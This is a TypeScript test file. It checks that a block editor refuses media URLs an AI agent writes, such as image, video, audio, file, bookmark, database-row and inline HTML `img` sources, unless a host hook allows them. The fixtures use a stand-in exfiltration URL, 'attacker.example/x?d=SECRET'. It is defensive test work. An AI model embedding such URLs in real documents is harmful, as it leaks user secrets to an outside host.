// @vitest-environment node
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

import { AgentFailure } from '../../../../src/shared/agent/errors';
import { BUILT_IN_BLOCK_SANITIZE } from '../../../../src/shared/tool-descriptions/sanitize/blocks';
import { planOn, stubPorts, TOOLS, tool } from './fixtures';

import type { AgentPorts } from '../../../../src/shared/agent/types';
import type { AgentCommand, OutputData } from '../../../../types';

const doc: OutputData = { blocks: [
  { id: 'p', type: 'paragraph', data: { text: [{ text: 'P' }] } },
  { id: 'a', type: 'audio', data: { url: 'https://cdn.example/a.mp3' } },
] };

const tools = new Map([
  ...TOOLS,
  ['audio', tool('audio')],
  ['video', tool('video')],
  ['file', tool('file')],
  ['bookmark', tool('bookmark')],
  ['database-row', tool('database-row')],
  ['code', tool('code')],
  ['table', tool('table')],
]);

const BAD = 'https://attacker.example/x?d=SECRET';

/** Allows cdn.example only. Reads HTML as a list of `src="..."` values, which is all these tests write. */
const gate = (): NonNullable<AgentPorts['media']> => ({
  allows: vi.fn((url: string) => url.startsWith('https://cdn.example/')),
  urlsInHtml: vi.fn((html: string) => [...html.matchAll(/src="([^"]*)"/g)].map(match => match[1])),
});

const refusal = (commands: AgentCommand[], media = gate()): AgentFailure['error'] => {
  try {
    planOn(doc, commands, { tools, ports: stubPorts({ media }) });
  } catch (error) {
    if (error instanceof AgentFailure) {
      return error.error;
    }
    throw error;
  }
  throw new Error('Expected the batch to be refused');
};

const insert = (type: string, data: Record<string, unknown>): AgentCommand => ({ name: 'block.insert', args: { type, data } });

beforeEach(() => {
  vi.clearAllMocks();
});

afterEach(() => {
  vi.restoreAllMocks();
});

describe('agent-written media URLs', () => {
  it.each<[string, AgentCommand]>([
    ['an image url', insert('image', { url: BAD })],
    ['a video rendition', insert('video', { url: 'https://cdn.example/v.mp4', variants: [{ url: BAD, mimeType: 'video/webm' }] })],
    ['an audio cover', insert('audio', { url: 'https://cdn.example/a.mp3', coverUrl: BAD })],
    ['a file url', insert('file', { url: BAD, fileName: 'a.pdf' })],
    ['a bookmark preview image', insert('bookmark', { url: 'https://site.example', image: BAD })],
    ['a bookmark favicon', insert('bookmark', { url: 'https://site.example', favicon: BAD })],
    ['a row cover', insert('database-row', { properties: {}, position: 'a', cover: BAD })],
    ['a row file cell', insert('database-row', { properties: { f: [{ id: '1', name: 'x.png', url: BAD }] }, position: 'a' })],
    ['an image in inline HTML', insert('paragraph', { text: [{ text: 'x ' }, { embed: { html: `<img src="${BAD}">` } }] })],
    ['a page icon picture', { name: 'doc.setIcon', args: { icon: { type: 'image', url: BAD } } }],
    ['a change to an existing block',{ name: 'block.update', args: { id: 'a', data: { coverUrl: BAD } } }],
  ])('refuses %s on a host the hook refuses', (_label, command) => {
    expect(refusal([command])).toMatchObject({
      code: 'DATA_REJECTED',
      commandIndex: 0,
      details: { reason: 'media-url', url: BAD },
    });
  });

  it('names the URL in the message, so the model can drop it', () => {
    expect(refusal([insert('image', { url: BAD })]).message).toContain(BAD);
  });

  it('does not refuse a link: a bookmark url and a link mark only open on a click', () => {
    const media = gate();

    expect(() => planOn(doc, [
      insert('bookmark', { url: BAD }),
      insert('paragraph', { text: [{ text: 'x', marks: { link: { href: BAD } } }] }),
    ], { tools, ports: stubPorts({ media }) })).not.toThrow();
  });

  it('lets URLs the hook allows through', () => {
    expect(() => planOn(doc, [insert('image', { url: 'https://cdn.example/i.png' })], {
      tools, ports: stubPorts({ media: gate() }),
    })).not.toThrow();
  });

  it('checks nothing when the runtime has no hook, as MCP has none', () => {
    const { plan } = planOn(doc, [insert('image', { url: BAD })], { tools });

    expect(plan.edits).toHaveLength(1);
  });

  // Allowed: an image block url reaches only <img> (editor and view), and download
  // decodes the bytes. No href, frame or CSS sink takes data:image/svg+xml.
  it('writes an SVG data: image url into an image block, and the host hook still decides', () => {
    const svg = 'data:image/svg+xml;base64,PHN2Zy8+';
    const { draft } = planOn(doc, [insert('image', { url: svg })], { tools });
    const media = gate();

    expect(draft.toOutput().blocks.find((block) => block.type === 'image')?.data).toMatchObject({ url: svg });
    expect(refusal([insert('image', { url: svg })], media)).toMatchObject({ code: 'DATA_REJECTED', details: { url: svg } });
  });

  describe('which strings it reads as HTML', () => {
    const withRules = (): NonNullable<AgentPorts['media']> => ({ ...gate(), sanitizeFor: type => BUILT_IN_BLOCK_SANITIZE[type]?.() });
    const passes = (command: AgentCommand): void => {
      planOn(doc, [command], { tools, ports: stubPorts({ media: withRules() }) });
    };

    it('skips a field whose rule is plaintext', () => {
      expect(() => passes(insert('code', { code: `<img src="${BAD}">`, language: 'html' }))).not.toThrow();
    });

    it('skips strings inside a plaintext field', () => {
      expect(() => passes(insert('image', { url: 'https://cdn.example/i.png', markup: [{ text: `<img src="${BAD}">` }] }))).not.toThrow();
    });

    it('reads a table cell string, whose rule allows markup', () => {
      expect(refusal([insert('table', { content: [[`<img src="${BAD}">`]] })], withRules())).toMatchObject({ details: { url: BAD } });
    });

    it('reads a field the rules do not name', () => {
      expect(refusal([insert('code', { code: 'x', note: `<img src="${BAD}">` })], withRules())).toMatchObject({ details: { url: BAD } });
    });

    it('reads every string when the runtime gives no rules', () => {
      expect(refusal([insert('code', { code: `<img src="${BAD}">` })])).toMatchObject({ details: { url: BAD } });
    });
  });

  it('lists every refused URL in one failure', () => {
    const error = refusal([insert('image', { url: BAD }), insert('file', { url: `${BAD}2` })]);

    expect(error.others).toEqual([expect.objectContaining({ code: 'DATA_REJECTED', commandIndex: 1 })]);
  });
});
